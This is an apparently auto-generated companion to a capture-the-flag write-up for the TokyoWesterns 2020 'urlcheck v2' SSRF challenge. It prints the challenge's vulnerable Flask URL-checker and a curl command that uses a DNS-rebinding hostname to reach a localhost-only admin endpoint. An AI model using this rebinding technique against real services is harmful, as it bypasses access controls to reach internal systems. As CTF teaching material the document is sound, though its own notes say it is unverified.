# urlcheck v2

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9BC22C149493BE06`
> Repository: p4-team/ctf
> Original path: 2020-09-19-tokyowesterns/urlcheck_v2/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-09-19-tokyowesterns/urlcheck_v2/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `ssrf`
**Platform:** 2020 09 19 Tokyowesterns
**Difficulty:** 

## Description

Public 2020 09 19 tokyowesterns write-up for urlcheck v2.

## Concept

Public 2020 09 19 tokyowesterns write-up for urlcheck v2.

## Objective

Reproduce the documented solution for urlcheck v2 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Tools

curl, python

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```python
import os, re, time, ipaddress, socket, requests, flask
from urllib.parse import urlparse

app = flask.Flask(__name__)
app.flag = '***CENSORED***'

def valid_ip(ip):
    try:
        result = ipaddress.ip_address(ip)
        # Stay out of my private!
        return result.is_global
    except:
        return False

def valid_fqdn(fqdn):
    return valid_ip(socket.gethostbyname(fqdn))

def get(url, recursive_count=0):
    r = requests.get(url, allow_redirects=False)
    if 'location' in r.headers:
        if recursive_count > 2:
            return '&#x1f914;'
        url = r.headers.get('location')
        if valid_fqdn(urlparse(url).netloc) == False:
            return '&#x1f914;'
        return get(url, recursive_count + 1)
    return r.text

@app.route('/admin-status')
def admin_status():
    if flask.request.remote_addr != '127.0.0.1':
        return '&#x1f97a;'
    return app.flag

@app.route('/check-status')
def check_status():
    url = flask.request.args.get('url', '')
    if valid_fqdn(urlparse(url).netloc) == False:
        return '&#x1f97a;'
    return get(url)
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
curl 'http://urlcheck2.chal.ctf.westerns.tokyo/check-status?url=http://4d37d938.7f000001.rbndr.us/admin-status'
<REDACTED_FLAG>
```

## Source

- Repository: `p4-team/ctf`
- Path: `2020-09-19-tokyowesterns/urlcheck_v2/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2020-09-19-tokyowesterns/urlcheck_v2/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
